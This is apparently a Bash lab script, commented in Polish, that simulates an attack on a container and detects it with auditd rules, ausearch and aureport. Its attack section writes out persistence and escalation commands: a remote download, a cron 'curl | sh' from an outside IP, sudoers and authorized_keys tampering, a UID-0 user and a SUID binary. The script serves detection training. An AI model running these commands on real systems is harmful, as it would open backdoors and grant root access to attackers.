#!/bin/bash
# Lab 19/03: auditd — reguły, analiza ausearch/aureport i wykrywanie (tło + atak przez aplikację Java).
# Docker Desktop/WSL2 nie pozwala na audyt jądra w kontenerze (tylko początkowa przestrzeń PID), więc kroki
# scenariusza wykonują się naprawdę pod strace, a emu.py stosuje reguły audit.rules i zapisuje audit.log w formacie
# jądra; analiza używa prawdziwych narzędzi ausearch/aureport z pakietu auditd. Wyjście: KLUCZ<TAB>base64.
set -u
export DEBIAN_FRONTEND=noninteractive
out() { printf '%s\t%s\n' "$1" "$(printf '%s' "$2" | base64 -w0)"; }
apt-get update -qq >/dev/null 2>&1
apt-get install -y -qq auditd strace openjdk-17-jdk-headless curl python3 procps sudo >/dev/null 2>&1
JAVA=/usr/lib/jvm/java-17-openjdk-amd64/bin/java
mkdir -p /tmp/st /opt/app /opt/release /w && cd /w
for f in emu.py App.java audit.rules naive.rules steps.json; do sed 's/\r$//' /lab/$f > /w/$f; done
groupadd -g 1001 alice && useradd -m -u 1001 -g 1001 -s /bin/bash alice
groupadd -g 1002 deploy && useradd -m -u 1002 -g 1002 -s /bin/bash deploy
groupadd -r -g 998 app && useradd -r -u 998 -g 998 -s /usr/sbin/nologin -d /opt/app app
printf 'spring.datasource.url=jdbc:postgresql://127.0.0.1:5432/app\n' > /opt/app/application.properties
chown -R app:app /opt/app && echo v2 > /opt/release/app.txt
echo 'deploy ALL=(root) NOPASSWD: /usr/bin/systemctl restart app.service' > /etc/sudoers.d/team
"$JAVA" -version >/dev/null 2>&1
TR=execve,openat,open,creat,rename,renameat,renameat2,unlink,unlinkat,chmod,fchmodat,connect,init_module,finit_module,mkdir,mkdirat,clone,clone3,fork,vfork
st() { local id=$1 user=$2; shift 2; strace -ff -ttt -s 512 -e trace=$TR -o /tmp/st/$id ${user:+-u $user} "$@" >/dev/null 2>&1; }

# ---------------- tło ----------------
st b1_alice alice bash -c 'ls /var/log >/dev/null; cat /etc/hostname; ps aux >/dev/null; grep -c x /etc/passwd'
st b2_cron "" bash -c 'cp /var/log/dpkg.log /var/log/dpkg.log.1; find /tmp -maxdepth 1 -name "*.old" -mtime +7 -delete'
st b3_deploy "" bash -c 'cp /opt/release/app.txt /opt/app/app.txt; chown app:app /opt/app/app.txt'
st b4_app app "$JAVA" /w/App.java normal
# ---------------- atak ----------------
st a1_rce app "$JAVA" /w/App.java payload 'id; uname -a; cat /etc/passwd > /tmp/.x; curl -s --connect-timeout 2 http://203.0.113.50/s.sh -o /tmp/.s; true'
st a2_sudoers "" bash -c 'echo "deploy ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/team'
st a3_sshkey "" bash -c 'mkdir -p /root/.ssh; echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIlab19attacker x@y" >> /root/.ssh/authorized_keys; chmod 600 /root/.ssh/authorized_keys'
st a4_user "" useradd -o -u 0 -g 0 -M -s /bin/bash sysupd
st a5_cron "" bash -c 'echo "*/5 * * * * root curl -s http://203.0.113.50/u | sh" > /etc/cron.d/updater'
st a6_suid "" chmod u+s /usr/bin/find
out STRACE_FILES "$(ls /tmp/st | wc -l)"
out STRACE_LINES "$(cat /tmp/st/* | wc -l)"

# ---------------- emulacja audytu ----------------
out EMU_CURATED "$(python3 emu.py audit.rules steps.json /tmp/st /w/audit.log)"
out EMU_NAIVE "$(python3 emu.py naive.rules steps.json /tmp/st /w/naive.log)"
out LOG_BYTES "$(wc -c < /w/audit.log) $(wc -c < /w/naive.log)"
out LOG_SAMPLE "$(grep -m1 -A4 'key="sudoers"' /w/audit.log)"

# ---------------- analiza prawdziwymi narzędziami ----------------
out AUREPORT_KEYS "$(aureport -if /w/audit.log -k --summary 2>&1)"
out AUREPORT_EXE "$(aureport -if /w/audit.log -x --summary 2>&1 | head -20)"
out AUREPORT_SUMMARY "$(aureport -if /w/audit.log 2>&1 | sed -n '1,25p')"
for k in sudoers rootkey identity cron app_exec app_net perm_mod susp_tools rootcmd; do
  out "TXT_$k" "$(ausearch -if /w/audit.log -k $k --format text 2>&1 | head -25)"
done
out INTERPRETED_SUDOERS "$(ausearch -if /w/audit.log -k sudoers -i 2>&1 | head -12)"
out INTERPRETED_EXEC "$(ausearch -if /w/audit.log -k app_exec -i 2>&1 | grep -E 'type=(EXECVE|SYSCALL)' | head -12)"
out AUID_DEPLOY "$(ausearch -if /w/audit.log -ua 1002 --format text 2>&1 | head -40)"
out CSV "$(ausearch -if /w/audit.log --format csv 2>/dev/null)"
echo DONE
